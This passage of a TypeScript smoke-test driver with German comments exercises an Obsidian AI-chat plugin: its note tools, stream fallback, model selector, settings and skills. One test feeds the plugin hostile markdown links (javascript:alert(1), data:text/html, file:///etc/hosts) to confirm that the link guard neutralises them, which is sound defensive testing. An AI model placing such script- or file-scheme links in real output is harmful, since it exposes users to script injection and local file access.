            delete app.plugins.plugins[${JSON.stringify(PROV76)}]; delete app.plugins.plugins[${JSON.stringify(ALT76)}];
            const p = ${PL};
            p.settings.toolsDisabled = [];
            await p.saveSettings();
            return true;
          `).catch(() => undefined);
          await schliesseEinstellungen(cdp).catch(() => undefined);
        }

        // 72–74. Werkzeuge ueber DENSELBEN Weg wie ask() (`buildTools().run`).
        const run = <T>(name: string, args: unknown): Promise<T> => cdp.evaluate<T>(`
          return await ${PL}.buildTools().run(${JSON.stringify(name)}, ${JSON.stringify(args)});
        `);
        const P72 = "72. list_notes nennt .base und .canvas auf einer eigenen Zeile und je Unterordner, ohne sie als Notizen zu zaehlen";
        const P73 = "73. open_note oeffnet eine vorhandene Notiz im Workspace, ein unbekannter Pfad legt nichts an";
        const P74 = "74. write_note create: eine gleichnamige Notiz in einem anderen Ordner wird abgewiesen und der vorhandene Pfad genannt";
        try {
          await cdp.evaluate(`
            for (const f of ["Smoke22", "Smoke22/Sub"]) if (!app.vault.getFolderByPath(f)) await app.vault.createFolder(f);
            for (const [p, c] of [["Smoke22/A.md", "a"], ["Smoke22/Sub/B.md", "b"], ["Smoke22/Board.base", "views: []"], ["Smoke22/Sub/Karte.canvas", "{}"]]) {
              const alt = app.vault.getFileByPath(p);
              if (alt) await app.vault.delete(alt);
              await app.vault.create(p, c);
            }
            return true;
          `);
          // 72
          const l72 = await run<{ ok: boolean; content?: string; error?: string }>("list_notes", { folder: "Smoke22" });
          const t72 = l72.content ?? l72.error ?? "";
          record(P72, l72.ok && /1 von 1 Notizen/.test(t72) && /Weitere lesbare Dateien \(1, keine Notizen.*Smoke22\/Board\.base/.test(t72) && /Smoke22\/Sub \(1 Notiz, 1 weitere lesbare Datei\)/.test(t72),
            `Ausgabe: ${t72.replace(/\s+/g, " ").slice(0, 260)}`);
          // 73
          const o73 = await run<{ ok: boolean }>("open_note", { path: "Smoke22/A.md" });
          await pause22(500);
          const aktiv = await cdp.evaluate<string>(`return app.workspace.getActiveFile()?.path ?? "";`);
          const o73b = await run<{ ok: boolean }>("open_note", { path: "Smoke22/Nichts.md" });
          const angelegt = await cdp.evaluate<boolean>(`return app.vault.getFileByPath("Smoke22/Nichts.md") !== null;`);
          record(P73, o73.ok && aktiv === "Smoke22/A.md" && !o73b.ok && !angelegt,
            `geoeffnet: ${o73.ok} · aktive Datei „${aktiv}“ · unbekannter Pfad abgelehnt: ${!o73b.ok} · dabei angelegt: ${angelegt}`);
          // 74
          const w74 = await run<{ ok: boolean; error?: string }>("write_note", { path: "Koda/A.md", content: "neu", mode: "create" });
          const da74 = await cdp.evaluate<boolean>(`return app.vault.getFileByPath("Koda/A.md") !== null;`);
          record(P74, !w74.ok && (w74.error ?? "").includes("Smoke22/A.md") && !da74,
            `abgewiesen: ${!w74.ok} · Fehler „${(w74.error ?? "").slice(0, 100)}“ · Koda/A.md angelegt: ${da74}`);
        } catch (error) { abbruch22(P72, error); abbruch22(P73, error); abbruch22(P74, error); } finally {
          await cdp.evaluate(`
            const f = app.vault.getFolderByPath("Smoke22");
            if (f) await app.vault.delete(f, true);
            const k = app.vault.getFileByPath("Koda/A.md");
            if (k) await app.vault.delete(k);
            return true;
          `).catch(() => undefined);
        }

        // 75. Netzfehler: die erste Verbindung bricht ab, die zweite Anfrage streamt wieder.
        const P75 = "75. Netzfehler-Fallback: bricht die erste Verbindung ab, streamt die zweite Anfrage wieder (stream:true) und die Antwort kommt an";
        const stub75 = await startLlmStub({
          models: ["smoke-model"],
          antwort: (_anfrage, n) => (n === 1 ? { text: "halb", abbruchNach: 0 } : { text: "Smoke-Antwort 75" }),
        });
        try {
          await setzeModell("smoke-model", stub75.url);
          await cdp.evaluate(`await ${PL}.ask("Smoke 75: Netzfehler"); return true;`);
          const chats = stub75.anfragen().filter((a) => a.route === "chat");
          const letzte = await cdp.evaluate<string>(`const l = ${PL}.chatLog; return l[l.length - 1]?.content ?? "";`);
          record(P75, chats.length >= 2 && chats[1]!.stream === true && letzte.includes("Smoke-Antwort 75"),
            `Chat-Anfragen ${chats.length} (soll >= 2) · 2. mit stream:true: ${chats[1]?.stream === true} · letzte Verlaufszeile „${letzte.slice(0, 40)}“`);
        } catch (error) { abbruch22(P75, error); } finally { await stub75.stop(); }

        // 77. Gemma 4 auf LM Studio schreibt das Denken OHNE Öffner in `content` und beendet es mit `<channel|>`
        // (Welle 23, Gegenprobe zu `onContentReset`). Gemessen wird der Anzeigetext WÄHREND des Stroms (der Denktext darf
        // dort nach dem Kanalende nicht mehr stehen) und die Antwort im Verlauf.
        const P77 = "77. Gemma 4 ohne Öffner: der Denktext steht im Denkblock, nicht in der Antwort (Stream und Verlauf)";
        const GEDANKE77 = "Ich wäge erst die Quellen ab und prüfe dann den Kontext.";
        const stub77 = await startLlmStub({
          models: ["google/gemma-4-e4b"],
          antwort: () => ({ stuecke: [GEDANKE77.slice(0, 20), GEDANKE77.slice(20) + "<channel|>", "Die fertige ", "Antwort."], takt: 500 }),
        });
        try {
          await setzeModell("google/gemma-4-e4b", stub77.url);
          await cdp.evaluate(`void ${PL}.ask("Smoke 77: Gemma"); return true;`);
          const live = await pollUntil<{ body: string; thought: string; hasBlock: boolean }>(cdp, `
            const b = [...document.querySelectorAll(".koda-streaming .okit-stream-body")].pop();
            if (!b || !(b.textContent || "").includes("fertige")) return null;
            const r = [...document.querySelectorAll(".koda-streaming .okit-stream-reasoning")].pop();
            return { body: (b.textContent || "").trim(), thought: r ? (r.textContent || "") : "", hasBlock: !!r };`, 20_000, 60).catch(() => null);
          await pollUntil<boolean>(cdp, `return ${PL}.busy ? null : true;`, 20_000);
          const letzte = await cdp.evaluate<string>(`const l = ${PL}.chatLog.filter((m) => m.role === "assistant"); return l[l.length - 1]?.content ?? "";`);
          record(P77,
            live !== null && live.hasBlock && live.thought.includes("wäge") && !live.body.includes("wäge") && !live.body.includes("channel")
              && letzte === "Die fertige Antwort.",
            live === null
              ? `kein laufender Strom mit „fertige“ gesehen · Verlauf „${letzte.slice(0, 80)}“`
              : `Strom-Anzeige „${live.body.slice(0, 60)}“ · Denkblock da: ${live.hasBlock} (${live.thought.slice(0, 30)}…) · Verlauf „${letzte.slice(0, 60)}“`);
        } catch (error) { abbruch22(P77, error); } finally { await stub77.stop(); }

        // 100–103. Modellzeile (Welle 27, K3): ein Stub mit zwei Modellen. Die Zeile steht über dem Verlauf; ihr Wechsel schreibt in dieselbe Stelle wie der Tab (die Zeile des
        // gesendeten Endpunkts), und `saveSettings()` (verwirft den Zwischenstand des Resolvers) darf die Anzeige nicht auf die erste Zeile zurückspringen lassen.
        const P100 = PUNKTE.find((n) => n.startsWith("102. "))!;
        const P101 = PUNKTE.find((n) => n.startsWith("103. "))!;
        const P102 = PUNKTE.find((n) => n.startsWith("104. "))!;
        const P103 = PUNKTE.find((n) => n.startsWith("105. "))!;
        const stubM = await startLlmStub({
          models: ["smoke-model", "smoke-model-2"],
          antwort: () => ({ stuecke: Array.from({ length: 10 }, (_, i) => `Absatz ${i}.\n\n`), takt: 400 }),
        });
        try {
          await setzeModell("smoke-model", stubM.url);
          await chatZeigen();
          const zeile = await pollUntil<{ zeilen: number; label: string; aria: string | null; neuLaden: boolean; denkInZeile: number; kopfZeilen: number; imComposer: number; optionen: string[]; wert: string }>(cdp, `
            const s = document.querySelector(".koda-root .okit-model-bar-select");
            // Auf die Liste DIESES Stubs warten: nach einem Endpunktwechsel zeigt die Zeile kurz die Liste des vorigen (der Abruf läuft noch).
            if (!s || ![...s.options].some((o) => o.value === "smoke-model-2")) return null;
            return { zeilen: document.querySelectorAll(".koda-root .okit-model-bar").length, label: document.querySelector(".koda-root .okit-model-bar-label")?.textContent ?? "",
              imComposer: document.querySelectorAll(".koda-input-bar > .okit-model-bar").length,
              aria: s.getAttribute("aria-label"), neuLaden: !!document.querySelector(".koda-root .okit-model-bar button"), denkInZeile: document.querySelectorAll(".koda-root .okit-model-bar .okit-thinking-control").length,
              kopfZeilen: document.querySelectorAll(".koda-header").length, optionen: [...s.options].map((o) => o.value), wert: s.value };`, 15_000, 250).catch(() => null);
          if (zeile === null) unmeasured(P100, "keine Modellzeile mit Liste im Chat-Tab gefunden");
          else record(P100, zeile.zeilen === 1 && zeile.imComposer === 1 && zeile.label === "" && /Koda/.test(zeile.aria ?? "") && zeile.neuLaden && zeile.denkInZeile === 1 && zeile.kopfZeilen === 0 && zeile.optionen.join("|") === "|smoke-model|smoke-model-2" && zeile.wert === "smoke-model",
            `Zeilen ${zeile.zeilen} (direktes Kind des Composers: ${zeile.imComposer}) · sichtbare Beschriftung „${zeile.label}“ (soll leer) · aria „${String(zeile.aria)}“ · Neu-laden ${zeile.neuLaden} · Denk-Steuerung in der Zeile ${zeile.denkInZeile} (soll 1) · Kopfzeilen ${zeile.kopfZeilen} (soll 0) · Optionen ${zeile.optionen.join(",")} · Wert ${zeile.wert}`);

          const waehle = (v: string): Promise<unknown> => cdp.evaluate(`
            const s = document.querySelector(".koda-root .okit-model-bar-select");
            s.value = ${JSON.stringify(v)}; s.dispatchEvent(new Event("change", { bubbles: true }));
            await new Promise((r) => setTimeout(r, 1200)); return true;`);
          const lies = (): Promise<{ gesendet: string; zeile: string; dropdown: string }> => cdp.evaluate(`
            const p = ${PL};
            return { gesendet: p.sentModel(), zeile: p.settings.endpoints[0]?.model ?? "", dropdown: document.querySelector(".koda-root .okit-model-bar-select")?.value ?? null };`);
          await waehle("smoke-model-2");
          const zwei = await lies();
          await waehle("");
          const auto = await lies();
          record(P101, zwei.gesendet === "smoke-model-2" && zwei.zeile === "smoke-model-2" && zwei.dropdown === "smoke-model-2" && auto.zeile === "" && auto.dropdown === "",
            `gewählt: gesendet „${zwei.gesendet}“ · Zeile „${zwei.zeile}“ · Dropdown „${zwei.dropdown}“ · Automatisch: Zeile „${auto.zeile}“ · Dropdown „${auto.dropdown}“`);

          await cdp.evaluate(`
            const p = ${PL};
            p.settings.endpoints = [{ url: ${JSON.stringify(stubM.url)}, model: "smoke-model-2" }];
            await p.saveSettings();
            await new Promise((r) => setTimeout(r, 1200)); return true;`);
          const tab = await lies();
          record(P102, tab.dropdown === "smoke-model-2" && tab.gesendet === "smoke-model-2", `Einstellung auf smoke-model-2: Dropdown „${tab.dropdown}“ · gesendet „${tab.gesendet}“`);

          // Die Denk-Steuerung steht nur bei einem Modell mit bekannter Familie (obsidian-kit 0.73.0): fuer diesen Punkt heisst das gesendete Modell qwen3.6-smoke (der Stub antwortet auf jede Kennung).
          await cdp.evaluate(`
            const p = ${PL};
            p.settings.endpoints = [{ url: ${JSON.stringify(stubM.url)}, model: "qwen3.6-smoke" }];
            await p.saveSettings();
            await new Promise((r) => setTimeout(r, 1000)); return true;`);
          await cdp.evaluate(`void ${PL}.ask("Smoke 103: Lauf"); return true;`);
          const imLauf = await pollUntil<{ dropdown: boolean; denk: boolean }>(cdp, `
            const d = document.querySelector(".koda-root .okit-model-bar-select")?.disabled === true;
            const k = document.querySelector(".koda-root .okit-model-bar .okit-thinking-control select")?.disabled === true;
            return d ? { dropdown: d, denk: k } : null;`, 15_000, 100).catch(() => null);
          await pollUntil<boolean>(cdp, `return ${PL}.busy ? null : true;`, 30_000);
          const danach = await cdp.evaluate<{ dropdown: boolean; denk: boolean }>(`
            return { dropdown: document.querySelector(".koda-root .okit-model-bar-select")?.disabled === true, denk: document.querySelector(".koda-root .okit-model-bar .okit-thinking-control select")?.disabled === true };`);
          record(P103, imLauf !== null && imLauf.dropdown && imLauf.denk && !danach.dropdown && !danach.denk,
            `im Lauf gesperrt: Dropdown ${String(imLauf?.dropdown)}, Denk-Dropdown ${String(imLauf?.denk)} · danach gesperrt: Dropdown ${String(danach.dropdown)}, Denk-Dropdown ${String(danach.denk)}`);
        } catch (error) {
          for (const n of [P100, P101, P102, P103]) if (!bilanz.eintraege().some((x) => x.name === n)) abbruch22(n, error);
        } finally { await stubM.stop(); }

        // 149. Warnung der Modellzeile als Text (obsidian-kit 0.115.0): erst mit erreichbarem Stub (keine Hinweiszeile, Gegenprobe), dann mit einem Port, auf dem niemand lauscht.
        const P149 = PUNKTE.find((n) => n.startsWith("149. "))!;
        const stubW = await startLlmStub({ models: ["smoke-model"], standard: "Stub-Antwort" });
        try {
          const hinweis = `
            const h = document.querySelector(".koda-root .okit-model-bar-hint");
            if (!h) return null;
            return { sichtbar: getComputedStyle(h).display !== "none" && h.getBoundingClientRect().height > 0, text: h.querySelector(".okit-status-label")?.textContent ?? "" };`;
          await setzeModell("smoke-model", stubW.url);
          await chatZeigen();
          await pollUntil<boolean>(cdp, `return [...document.querySelectorAll(".koda-root .okit-model-bar-select option")].some((o) => o.value === "smoke-model") ? true : null;`, 15_000, 250);
          await new Promise((r) => setTimeout(r, 500));
          const gut = await cdp.evaluate<{ sichtbar: boolean; text: string } | null>(hinweis);
          await setzeModell("smoke-model", "http://127.0.0.1:9");
          const tot = await pollUntil<{ sichtbar: boolean; text: string }>(cdp, hinweis.replace("return { sichtbar", "const r = { sichtbar").replace(/\?\? "" \};$/, '?? "" }; return r.sichtbar && r.text !== "" ? r : null;'), 20_000, 250).catch(() => null);
          if (bilderOrdner !== "" && tot !== null) {
            mkdirSync(bilderOrdner, { recursive: true });
            writeFileSync(`${bilderOrdner}/modellzeile-warnung.png`, await capture(cdp, (await boxOf(cdp, ".koda-root")) ?? undefined));
          }
          record(P149, gut !== null && !gut.sichtbar && tot !== null,
            `erreichbar: Hinweiszeile sichtbar ${String(gut?.sichtbar)} (soll false) · nicht erreichbar: ${tot === null ? "keine Hinweiszeile in 20 s" : `„${tot.text}“`}`);
        } catch (error) {
          abbruch22(P149, error);
        } finally { await stubW.stop(); }

        // 104. Linkschutz (Welle 27, Kit 0.70.0): die Antwort trägt fünf Links mit gefährlichen Schemata, einen `[[javascript:…]]` und einen gewöhnlichen inneren Link. Gemessen wird der Strom UND der Verlauf
        // nach dem Neuzeichnen (`renderLog` ging bis dahin am Wächter vorbei: `file:`, `obsidian:` und `app:` blieben dort klickbar).
        const P104 = PUNKTE.find((n) => n.startsWith("106. "))!;
        const MD104 = "[js](javascript:alert(1)) [data](data:text/html,x) [file](file:///etc/hosts) [obs](obsidian://open?vault=x) [app](app://local/x) [[javascript:alert(1)]] [rel](foo) [ok](https://example.com)";
        const stub104 = await startLlmStub({ models: ["smoke-model"], antwort: () => ({ stuecke: [MD104 + "\n\n", "Zweiter Absatz.\n\n", "Dritter Absatz.\n\n"], takt: 900 }) });
        try {
          await setzeModell("smoke-model", stub104.url);
          await chatZeigen();
          await cdp.evaluate(`void ${PL}.ask("Smoke 104: Links"); return true;`);
          const linkLage = (wurzel: string) => `
            const a = [...document.querySelectorAll(${JSON.stringify(wurzel)} + " a")];
            const schema = (s) => a.filter((x) => (x.getAttribute("href") || "").toLowerCase().startsWith(s)).length;
            return { gesamt: a.length, js: schema("javascript:"), data: schema("data:"), file: schema("file:"), obs: schema("obsidian:"), app: schema("app:") };`;
          const strom = await pollUntil<{ gesamt: number; js: number; data: number; file: number; obs: number; app: number }>(cdp, linkLage(".koda-streaming .okit-stream-body").replace("return {", "const r = {").replace(/;\s*$/, "; return r.gesamt >= 8 ? r : null;"), 20_000, 150).catch(() => null);
          await pollUntil<boolean>(cdp, `return ${PL}.busy ? null : true;`, 30_000);
          await new Promise((r) => setTimeout(r, 800));
          const verlauf = await cdp.evaluate<{ gesamt: number; js: number; data: number; file: number; obs: number; app: number }>(linkLage(".koda-assistant:not(.koda-streaming) .markdown-rendered, .koda-assistant:not(.koda-streaming)"));
          // Ein gekappter Link (ohne href) soll im fertigen Antworttext wie Text aussehen (obsidian-kit 0.72.0): keine Unterstreichung, kein Zeiger, die Farbe des
          // Umfelds. Der Verlauf steht in `.koda-assistant`, nicht in `.okit-stream-body`: die Kit-Regeln `.okit-stream-body a:not([href])` greifen dort nicht.
          const stil = await cdp.evaluate<{ gekappt: number; wieLink: number }>(`
            const a = [...document.querySelectorAll(".koda-assistant:not(.koda-streaming) a")];
            const gekappt = a.filter((x) => !x.hasAttribute("href"));
            const wieLink = gekappt.filter((x) => { const c = getComputedStyle(x); return c.textDecorationLine !== "none" || c.cursor === "pointer" || c.color !== getComputedStyle(x.parentElement).color; }).length;
            return { gekappt: gekappt.length, wieLink };`);
          const klick = await cdp.evaluate<{ gefaehrlich: number; gewoehnlich: number; gefunden: [boolean, boolean] }>(`
            // Koda oeffnet ueber den Kit-Baustein openNote (getLeaf + openFile) und nur Ziele, die es gibt: foo.md fuer die Probe anlegen.
            const w = app.workspace; const orig = w.getLeaf; let n = 0;
            const angelegt = app.vault.getAbstractFileByPath("foo.md") ? null : await app.vault.create("foo.md", "");
            await new Promise((r) => setTimeout(r, 500));
            w.getLeaf = () => { n++; return { openFile: () => Promise.resolve() }; };
            try {
              const finde = (h) => [...document.querySelectorAll(".koda-assistant a.internal-link")].find((x) => x.getAttribute("data-href") === h);
              const gef = finde("javascript:alert(1)"); const gew = finde("foo");
              gef?.dispatchEvent(new MouseEvent("click", { bubbles: true, cancelable: true }));
              const nachGef = n;
              gew?.dispatchEvent(new MouseEvent("click", { bubbles: true, cancelable: true }));
              return { gefaehrlich: nachGef, gewoehnlich: n - nachGef, gefunden: [!!gef, !!gew] };
            } finally { w.getLeaf = orig; if (angelegt) await app.vault.delete(angelegt); }`);
          const tot = (x: { js: number; data: number; file: number; obs: number; app: number } | null): boolean => x !== null && x.js + x.data + x.file + x.obs + x.app === 0;
          record(P104, stil.gekappt >= 5 && stil.wieLink === 0 && tot(strom) && strom!.gesamt >= 8 && tot(verlauf) && verlauf.gesamt >= 8 && klick.gefunden[0] && klick.gefunden[1] && klick.gefaehrlich === 0 && klick.gewoehnlich === 1,
            `Strom: ${strom === null ? "kein Strom mit allen Links gesehen" : `${strom.gesamt} Links, mit Ziel: js ${strom.js}, data ${strom.data}, file ${strom.file}, obsidian ${strom.obs}, app ${strom.app}`} · Verlauf: ${verlauf.gesamt} Links, mit Ziel: js ${verlauf.js}, data ${verlauf.data}, file ${verlauf.file}, obsidian ${verlauf.obs}, app ${verlauf.app} · gekappte Links im Verlauf: ${stil.gekappt}, davon wie ein Link gezeichnet (Unterstreichung, Zeiger oder Linkfarbe): ${stil.wieLink} (soll 0) · Klick auf [[javascript:…]]: ${klick.gefaehrlich}× geöffnet (soll 0) · auf einen gewöhnlichen inneren Link: ${klick.gewoehnlich}× (soll 1)`);
        } catch (error) { abbruch22(P104, error); } finally { await stub104.stop(); }

        // 105. Einstellungsgruppe „Links and images in answers“ (Kit `link-settings`): zwei Schalter, beide aus, ein Klick schreibt die Einstellung und zurück.
        const P105 = PUNKTE.find((n) => n.startsWith("107. "))!;
        try {
          await cdp.evaluate(`app.setting.open(); app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.settingsLayout = "pages";
      app.setting.openTabById(${JSON.stringify(PLUGIN_ID)}); await new Promise((r) => setTimeout(r, 1500)); return true;`);
          const sicht = await attachTo("settings", port, vault);
          if (!sicht) unmeasured(P105, "Einstellungsfenster nicht gefunden");
          else {
            try {
              await oeffneSeite(sicht, "chat");
              const liesDom = `
                const gruppe = [...document.querySelectorAll(".setting-item")].filter((e) => ["Allow obsidian:// links", "Show local images from the vault"].includes(e.querySelector(".setting-item-name")?.textContent ?? ""));
                return { zeilen: gruppe.length, an: gruppe.map((e) => e.querySelector(".checkbox-container")?.classList.contains("is-enabled") ?? null) };`;
              const liesWerte = (): Promise<{ links: boolean; bilder: boolean }> => cdp.evaluate(`
                const p = ${PL}; return { links: p.settings.allowObsidianLinks, bilder: p.settings.allowLocalImages };`);
              const klick = `
                const z = [...document.querySelectorAll(".setting-item")].find((e) => e.querySelector(".setting-item-name")?.textContent === "Allow obsidian:// links");
                z?.querySelector(".checkbox-container")?.click(); await new Promise((r) => setTimeout(r, 700)); return true;`;
              const dom = await sicht.evaluate<{ zeilen: number; an: (boolean | null)[] }>(liesDom);
              const vorher = await liesWerte();
              await sicht.evaluate(klick);
              const an = await liesWerte();
              await sicht.evaluate(klick);
              const zurueck = await liesWerte();
              record(P105, dom.zeilen === 2 && dom.an.every((x) => x === false) && vorher.links === false && vorher.bilder === false && an.links === true && an.bilder === false && zurueck.links === false,
                `Zeilen ${dom.zeilen} · vorher links ${String(vorher.links)}/Bilder ${String(vorher.bilder)} · nach dem Klick links ${String(an.links)} · zurück ${String(zurueck.links)}`);
            } finally { sicht.close(); await schliesseEinstellungen(cdp).catch(() => undefined); }
          }
        } catch (error) { abbruch22(P105, error); }


        // 78. Argumente eines Anbieter-Werkzeugs werden VOR dem Aufruf gegen sein Schema geprueft (Vertrag tool-provider).
        const P78 = "78. Anbieter-Werkzeug: ein Aufruf gegen das Schema (Pflichtfeld fehlt, unmögliches Datum) erreicht den Anbieter nicht, ein gültiger schon";
        const PROV78 = "koda-smoke-provider-78";
        try {
          if (await cdp.evaluate<boolean>(`return !!app.plugins.plugins[${JSON.stringify(PROV78)}];`)) {
            unmeasured(P78, "uebersprungen — ein Eintrag unter der Stub-Id existiert bereits");
          } else {
            await cdp.evaluate(`
              window.__kodaSmoke78 = [];
              app.plugins.plugins[${JSON.stringify(PROV78)}] = { api: { version: 1, tools: () => [
                { name: "smoke78_plan", description: "Smoke 78", parameters: { type: "object", properties: { title: { type: "string", minLength: 1 }, day: { type: "string", format: "date" } }, required: ["title"] }, writes: false },
              ], executeTool: async (n, a) => { window.__kodaSmoke78.push(a); return { ok: true, content: "angelegt" }; } } };
              return true;
            `);
            const r78 = await cdp.evaluate<{ schlecht: { ok: boolean; error?: string }; gut: { ok: boolean; content?: string }; erreicht: unknown[] }>(`
              const t = ${PL}.buildTools();
              const schlecht = await t.run("smoke78_plan", { day: "2026-02-31" });
              const gut = await t.run("smoke78_plan", { title: "x", day: "2026-03-01", erfunden: 1 });
              return { schlecht, gut, erreicht: window.__kodaSmoke78 };
            `);
            record(P78,
              !r78.schlecht.ok && /title/.test(r78.schlecht.error ?? "") && /day/.test(r78.schlecht.error ?? "")
                && r78.gut.ok && r78.erreicht.length === 1 && JSON.stringify(r78.erreicht[0]) === JSON.stringify({ title: "x", day: "2026-03-01" }),
              `ungültiger Aufruf: „${(r78.schlecht.error ?? "").slice(0, 140)}“ · Anbieter erreicht ${r78.erreicht.length}× (soll 1) mit ${JSON.stringify(r78.erreicht[0])}`);
          }
        } catch (error) { abbruch22(P78, error); } finally {
          await cdp.evaluate(`delete app.plugins.plugins[${JSON.stringify(PROV78)}]; delete window.__kodaSmoke78; return true;`).catch(() => undefined);
        }
      }

      // --- 79–85. Fähigkeiten und Arbeiten (Plan 1, Welle 24) ----
      // Der Treiber setzt jeden Zustand, den er anlegt, VOR dem Lauf zurück (Skills, Arbeits-Notiz, Notizen, Sitzungszustand)
      // und räumt nach dem Lauf alles ab, was er angelegt hat — ein abgebrochener Vorlauf misst sonst seinen eigenen Rest.
      {
        const PL = `app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]`;
        const pause = (ms: number): Promise<void> => new Promise((r) => setTimeout(r, ms));
        const abbruch = (name: (typeof PUNKTE)[number], error: unknown): void => unmeasured(name, `Abbruch: ${errorMessage(error)}`);
        const P79 = "79. Tab „Fähigkeiten“: sichtbar, ein Klick auf „ganz“ bringt den Skill-Text in den nächsten Prompt, der Overlay-Punkt erscheint und verschwindet mit dem Zurückschalten";
        const P80 = "80. Skill im Gespräch abgeschaltet: fehlt im Prompt, load_skill lehnt ab, ein früheres load_skill-Ergebnis wird in der Projektion zum Hinweis und steht im Chat wörtlich";
        const P81 = "81. Arbeit mit „übrige-skills: aus“: nur die genannten Skills im Prompt, Modus und Tiefe aus der Arbeit, Ordner zu Einzelpfaden, ungültige und fehlende Einträge als Hinweis";
        const P82 = "82. „Speichern“ schreibt die Abweichung in die Arbeits-Notiz, der Text darunter bleibt; der Schalter „Hinweis statt zweitem Skill-Text“ schaltet die Regel ab";
        const P83 = "83. Sitzungs-Marke: nach einer Frage steht sie im JSONL, nach dem Neuladen sind Arbeit und Overlay zurück, „Neues Gespräch“ behält die Arbeit und leert das Overlay";
        const P84 = "84. „/“-Menü: zwei Gruppen, Enter wählt und sendet nicht, Escape schließt, bei geschlossener Liste sendet Enter wie bisher, eine URL öffnet nichts";
        const P85 = "85. Regler „Tiefe“ im Kontext-Tab gilt für das Gespräch: die wirksame Tiefe ändert sich, die Einstellung nicht";
        const BODY_A = "MARKER-A-79 Text von Skill A.";
        const ARBEIT_TEXT = "Freitext fuer mich, geht nicht ans Modell.";
        const ARBEIT_NOTE = [
          "---", "koda: arbeit", "skills:", "  smoke79-a: ganz", "übrige-skills: aus", "werkzeuge:", "  write_skill: aus", '  move_note: "on"',
          "kontext:", "  modus: note", "  tiefe: 2", "  notizen:", "    - Smoke79Ordner/", "    - Nirgends79.md", "---", ARBEIT_TEXT, "",
        ].join("\n");
        const zeile = (name: string): string => `[...document.querySelectorAll(".koda-ab-body .koda-ab-row")].find((r) => r.querySelector(".koda-ab-name")?.textContent === ${JSON.stringify(name)})`;
        const zustand = { gesichert: false };
        try {
          // Vorlauf: Zustand sichern, Kulisse neu schreiben (Zurücksetzen VOR dem Lauf, nicht nur danach).
          await cdp.evaluate(`
            const p = ${PL};
            window.__kodaSmoke79 = { session: JSON.stringify(p.session), hint: p.settings.skillHintInHistory };
            const ensure = async (d) => { if (!app.vault.getFolderByPath(d)) await app.vault.createFolder(d); };
            const mk = async (path, content) => { const f = app.vault.getFileByPath(path); if (f) await app.vault.modify(f, content); else await app.vault.create(path, content); };
            for (const d of ["Koda/Skills", "Koda/Arbeiten", "Smoke79Ordner", "Smoke79Ordner/sub"]) await ensure(d);
            await mk("Koda/Skills/smoke79-a.md", "---\\ndescription: Smoke Skill A\\n---\\n${BODY_A}");
            await mk("Koda/Skills/smoke79-b.md", "---\\ndescription: Smoke Skill B\\npinned: true\\n---\\nMARKER-B-79 Text von Skill B.");
            await mk("Koda/Arbeiten/Smoke79.md", ${JSON.stringify(ARBEIT_NOTE)});
            await mk("Smoke79Ordner/n1.md", "n1");
            await mk("Smoke79Ordner/sub/n2.md", "n2");
            p.settings.skillHintInHistory = true;
            p.chooseArbeit(null);
            p.resetOverlay();
            return true;
          `);
          zustand.gesichert = true;
          const bereit = await pollUntil<boolean>(cdp, `
            const p = ${PL};
            p.refreshArbeiten();
            await p.readSkills();
            const a = p.arbeiten.find((x) => x.name === "Smoke79");
            return a && (a.kontext.notizen ?? []).length === 2 && p.skillNames().includes("smoke79-a") && p.skillNames().includes("smoke79-b") ? true : null;`, 10_000, 300);
          if (!bereit) throw new Error("Kulisse (Skills, Arbeit) wurde vom metadataCache nicht gelesen");
          const prompt = (): Promise<string> => cdp.evaluate<string>(`return await ${PL}.previewSystemPrompt();`);

          // 79. Der Tab, ein echter Klick auf den Schalter, der Prompt, der Punkt.
          try {
            await cdp.evaluate(`const p = ${PL}; if (p.views().length === 0) await p.activateView(); app.commands.executeCommandById(${JSON.stringify(PLUGIN_ID + ":tab-abilities")}); return true;`);
            const tab = await pollUntil<{ h: number; rows: number }>(cdp, `
              const b = document.querySelector(".koda-ab-body"); const r = b?.getBoundingClientRect();
              const rows = b ? b.querySelectorAll(".koda-ab-row").length : 0;
              return r && r.height > 0 && ${zeile("smoke79-a")} ? { h: Math.round(r.height), rows } : null;`, 10_000, 300);
            const vorher = await prompt();
            await cdp.evaluate(`${zeile("smoke79-a")}.querySelector('.okit-segmented-btn[data-value="ganz"]').click(); return true;`);
            const nachher = await pollUntil<string>(cdp, `const t = await ${PL}.previewSystemPrompt(); return t.includes(${JSON.stringify("MARKER-A-79")}) ? t : null;`, 8000, 300);
            const punkt = await pollUntil<{ dots: number; aktiv: string }>(cdp, `
              const row = ${zeile("smoke79-a")};
              const dots = row ? row.querySelectorAll(".koda-ab-dot[aria-label]").length : 0;
              const aktiv = row?.querySelector(".okit-segmented-btn.is-active")?.getAttribute("data-value") ?? "";
              return dots > 0 && aktiv === "ganz" ? { dots, aktiv } : null;`, 8000, 300);
            await cdp.evaluate(`${zeile("smoke79-a")}.querySelector('.okit-segmented-btn[data-value="beschreibung"]').click(); return true;`);
            const zurueck = await pollUntil<{ ohneText: boolean; ohnePunkt: boolean; leer: boolean }>(cdp, `
              const t = await ${PL}.previewSystemPrompt();
              const row = ${zeile("smoke79-a")};
              const ohnePunkt = !!row && row.querySelectorAll(".koda-ab-dot[aria-label]").length === 0;
              const leer = Object.keys(${PL}.session.overlay.skills).length === 0;
              return !t.includes("MARKER-A-79") && ohnePunkt && leer ? { ohneText: true, ohnePunkt, leer } : null;`, 8000, 300);
            record(P79, tab !== null && !vorher.includes("MARKER-A-79") && nachher !== null && punkt !== null && zurueck !== null,
              `Tab sichtbar ${tab ? `${tab.h} px, ${tab.rows} Zeilen` : "nein"} · vorher ohne Text: ${!vorher.includes("MARKER-A-79")} · nach Klick „ganz“ im Prompt: ${nachher !== null} unter ## Skills: ${nachher?.includes("## Skills") === true} · Punkt: ${punkt?.dots ?? 0} · nach Zurückschalten: ohne Text ${zurueck?.ohneText === true}, ohne Punkt ${zurueck?.ohnePunkt === true}, Overlay leer ${zurueck?.leer === true}`);
          } catch (error) { abbruch(P79, error); }

          // 80. Abgeschaltet: Prompt, load_skill, Projektion (Regel direkt, Kontrolle mit „Beschreibung“), Chat wörtlich.
          try {
            const r80 = await cdp.evaluate<{ beschr: string | null; ganz: string | null; aus: string | null; imPrompt: boolean; ablehnung: { ok: boolean; error?: string }; imLog: boolean; verfuegbar: boolean }>(`
              const p = ${PL};
              const body = "### smoke79-a\\nSmoke Skill A\\n\\n${BODY_A}";
              p.chatLog = [
                { role: "user", content: "Smoke 80" },
